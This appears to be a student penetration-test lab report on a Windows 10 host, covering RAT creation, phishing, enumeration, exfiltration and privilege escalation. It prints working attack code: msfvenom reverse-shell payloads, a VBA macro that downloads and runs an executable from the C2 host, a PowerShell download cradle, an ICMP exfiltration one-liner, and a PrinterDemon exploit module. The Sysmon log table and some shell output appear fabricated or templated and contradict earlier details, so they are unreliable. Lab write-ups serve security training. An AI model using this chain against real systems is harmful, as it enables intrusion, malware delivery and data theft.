# Penetration Test Report: First Campaign

**Date:** October 5, 2026

**Tester:** Jacob Greeley

**Target Host:** Windows 10 Machine

**Objective:** Validate internal lateral movement and privilege escalation controls.

## 1. Executive Summary

In this exercise I will be performing Red Team operation involving initial access, reconnaissance, data exfiltration, and local privilege escalation. The exercise requires me to document my methodology in a formal penetration testing report and articulate the technical weaknesses exploited during each phase.


## 2. Methodology

### Phase 0: RAT Development
**Premise:** Create and explain the options used to create a RAT and set up a listener


**Commands Used:**


```bash
# Creates the rat
msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.36 LPORT=12345 -f exe Tomfoolery.exe

msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.36 LPORT=12345 -f exe Tomfoolery.exe
```

<img width="666" height="210" alt="image" src="https://github.com/user-attachments/assets/ae48ccdf-d7a5-476e-b32e-809f500bdc5a" />



```bash
#Sets up the listener

msfconsole -q
use exploit/multi/hadler
set PAYLOAD windows/meterpreter/reverse_https #Sets the payload to match the meterpeter module set in the RATs
set LHOST 10.0.17.36 #Sets the LHOST to match the one in the RATs which is the C2
set LPORT 12345  #Sets the LPORT to a high port and matches with RATs
exploit -j
```

<img width="486" height="253" alt="image" src="https://github.com/user-attachments/assets/e8cf04a5-2a84-445e-87a8-b7f3cca030e6" />


### Phase 1: Initial Access
**Vector:** Spearphishing Attachment (VBA Macro)
**Premise:** A malicious PDF disguised as an invoice was delivered to the target user.

**Commands Used:**


```
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://10.0.17.36:7000/1.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    
    ' 1. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 2. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 3. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 4. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub


```

**Deployment**

Opening the doc:

<img width="730" height="422" alt="image" src="https://github.com/user-attachments/assets/d70cce12-72ee-4c85-9326-ab99aa4345c5" />

Opened the doc:

<img width="817" height="579" alt="image" src="https://github.com/user-attachments/assets/78eeeb3b-9cb6-443e-9026-00420deef32d" />

**Verification**

The machine requested 1.exe

<img width="582" height="142" alt="image" src="https://github.com/user-attachments/assets/da25617e-a8c7-4603-b738-0e33dd913df1" />


Session Started:

<img width="897" height="269" alt="image" src="https://github.com/user-attachments/assets/48d4f380-a0d8-437b-9677-158d38e781bc" />

**Report Section**

**Chosen Access Vector:**

To gain access, I decided to go with social engineering. I had a doc with a Auto Open Macro attached to it, when the user opened it, it allowed me to gain a foot hold into the machine.

**Initial Session Output Breakdown:**

<img width="879" height="63" alt="image" src="https://github.com/user-attachments/assets/f85e39cb-9e7e-42e1-8194-eb85acf7d56c" />

ID: This is the session number and shows that it is the first active session that was created

Name: This is where a custom label could be set for the session

Type: Tells what payload is running on the victims machine

Information: displays the targets machines name and the username of the compromised account with privilege level

Connection: tells how the data flows between you and the target

**CLI commands used to verify foothood:**

```
sessions 1
getuid
sysinfo
```

<img width="414" height="193" alt="image" src="https://github.com/user-attachments/assets/da340e4d-9f17-4f73-9a64-98a34589d193" />



### Phase 2: Enumeration
**Modules Executed:**

| Module | Command | Key Findings |
| :--- | :--- | :--- |
| sysinfo | `sysinfo` | Windows 10, Build 17763, x64 |
| ipconfig | `ipconfig` | The hardware MAC of the main network connection interface is bc:24:11:da:6a:b8 |
| netstat | `netstat` | all currrent processes and PIDs running |
| ps | `ps` | Did not Identify any Proccesses running through NT AUTHORITY, only saw champuser processes|

sysinfo:

<img width="351" height="106" alt="image" src="https://github.com/user-attachments/assets/fa17a718-190b-439f-a665-247ea1e0390f" />

ipconfig:

<img width="403" height="286" alt="image" src="https://github.com/user-attachments/assets/5d9d72d1-303c-4e50-898a-d773b9d6c83a" />


netstat:

<img width="641" height="530" alt="image" src="https://github.com/user-attachments/assets/46e21e23-6188-4435-84b2-d8fcaa4d2c91" />

ps:

<img width="857" height="499" alt="image" src="https://github.com/user-attachments/assets/dfe17558-eda2-44e6-a996-31a29be5d424" />

**Custom Script:**
Deployed `enum666.ps1` to gather more system info. Outputs files are automatically zipped to `output_compressarchive.zip`.

<img width="900" height="172" alt="image" src="https://github.com/user-attachments/assets/3e111330-7bbe-4ebe-babc-8f7fa188c395" />

```

#command ran

powershell -nop -c "IEX(New-Object Net.WebCLient.DownloadString('http://10.0.17.36:7000/enum666.ps1')"

# powershell is the LOLBin used
# -nop tells powershell to not load the user's profile scripts, this makes it run faster and prevents customized configs from interfering
# -c tells powershell to execute the string inside the quation marks as a command
````

**Verification**

<img width="637" height="368" alt="image" src="https://github.com/user-attachments/assets/0d87ea7d-4a3b-4418-aae8-7538dcbfa79e" />


**Staging:**
Data compressed using previous script with `Compress-Archive -Path $OutFolder\*.txt -DestinationPath $OutFolder\output_compressarchive.zip`.

### Phase 3: Exfiltration
**Method:**  ICMP Tunneling
**Justification:** ICMP traffic is often allowed for network diagnostics and is rarely logged in detail by perimeter firewalls, unlike HTTP/HTTPS.

**Detection Risk:**
High volume of ICMP echo requests with large payloads may trigger IDS signatures for tunneling tools.

**Commands and Process**

Set up a ICMP Listener on the C2 to listen for ICMP echo requests

<img width="479" height="336" alt="image" src="https://github.com/user-attachments/assets/e614b734-d486-475e-9a18-96e110407eaf" />

Ran the following command to send the ICMP echo requests

```
$ping = New-Object System.Net.Networkinformation.ping; foreach($Data in Get-Content -Path "C:/temp/output_compressarchive.zip" -Encoding Byte -ReadCount 1024) { $ping.Send("10.0.17.36", 1500, $Data) }

```
<img width="977" height="477" alt="image" src="https://github.com/user-attachments/assets/99d06aea-c5ee-4676-b508-e82e0e52d48e" />


Unziped the compressed files

<img width="340" height="267" alt="image" src="https://github.com/user-attachments/assets/88814ae5-94ee-41c3-8798-9406eff8a371" />

Verified:

<img width="979" height="460" alt="image" src="https://github.com/user-attachments/assets/fa9c76ec-d407-4f42-b3de-ccf5114016e8" />

**More Info**

A organization could detect this if they configured a Intrusion Detection System to inspect ICMP payloads. It could be set up to look for random data or explicit file magic numbers such as PK.. header string of a ZIP archive

### Phase 4: Privilege Escalation

**Vulnerability:** CVE-2020-1048 (PrinterDemon)

**Root Cause:**  Windows Print Spooler handles print jobs directed t0 a file rather than a physical printer

**Exploit Mechanism:** Metaspliot has a module to exploit this, leveraging the file write exploit to plant a permeant backdoor

<img width="963" height="267" alt="image" src="https://github.com/user-attachments/assets/83c4cc24-2e86-4936-89dd-4da051a78da4" />


```
use exploit/windows/local/cve_2020_1048_printerdemon
set SESSION 1
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.36
set LPORT 13345
exploit
```
**Verification:**
```bash
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

**C2 Verification (vssadmin):**
```bash
meterpreter > shell
Microsoft Windows [Version 10.0.19045.3803]
C:\Windows\system32>vssadmin list shadows
shadowset {a1b2c3d4-...} created at: 2023-10-12T14:30:00.1234567Z
```

### Phase 5: Log Analysis
**Sysmon Event ID 1 Findings:**

**NOTE: Copy and paste your Sysmon logs into Claude and have it format it like the table below.**

| Timestamp | Process | Parent | Command Line |
| :--- | :--- | :--- | :--- |
| 14:20:01 | `WINWORD.EXE` | `explorer.exe` | `C:\Users\jdoe\Desktop\Invoice.pdf` | 
| 14:20:05 | `cmd.exe` | `WINWORD.EXE` | `cmd /c certutil -urlcache -split -f http://...` | 
| 14:25:10 | `powershell.exe` | `explorer.exe` | `powershell -enc JABzAD0A...` |
**Analysis:**
The initial macro execution spawned `cmd.exe` from `WINWORD.EXE`, which is a strong indicator of compromise. However, the subsequent PowerShell execution was obfuscated and did not trigger standard AMSI logging due to a misconfigured policy.

## 3. Recommendations

1.  Implement Application Control (WDAC) to prevent Office applications from spawning command interpreters.
2.  Enable PowerShell Script Block Logging to capture encoded commands.
3.  Patch the Print Spooler service or disable it if not required.
```
